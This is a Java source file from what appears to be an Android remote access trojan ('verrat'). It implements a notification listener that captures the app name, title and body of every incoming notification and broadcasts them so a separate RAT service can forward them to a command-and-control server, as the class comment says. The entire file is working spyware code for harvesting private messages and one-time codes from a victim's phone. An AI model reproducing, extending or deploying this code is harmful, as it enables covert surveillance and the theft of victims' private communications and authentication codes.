package com.verrat.client.modules;

import android.app.Notification;
import android.content.Intent;
import android.os.Bundle;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import android.util.Log;
import org.json.JSONArray;
import org.json.JSONObject;

/**
 * Captures all incoming notifications and broadcasts them
 * so RatService can forward them to C2.
 */
public class NotificationListenerService
        extends android.service.notification.NotificationListenerService {

    private static final String TAG    = "NotifListener";
    public  static final String ACTION = "com.verrat.client.NOTIFICATION";

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        try {
            Notification notif = sbn.getNotification();
            Bundle extras = notif.extras;
            String title  = extras.getString(Notification.EXTRA_TITLE, "");
            CharSequence text = extras.getCharSequence(Notification.EXTRA_TEXT);

            JSONObject obj = new JSONObject();
            obj.put("app",   sbn.getPackageName());
            obj.put("title", title);
            obj.put("body",  text != null ? text.toString() : "");

            Intent broadcast = new Intent(ACTION);
            broadcast.putExtra("data", obj.toString());
            sendBroadcast(broadcast);
        } catch (Exception e) {
            Log.e(TAG, "onNotificationPosted: " + e.getMessage());
        }
    }
}
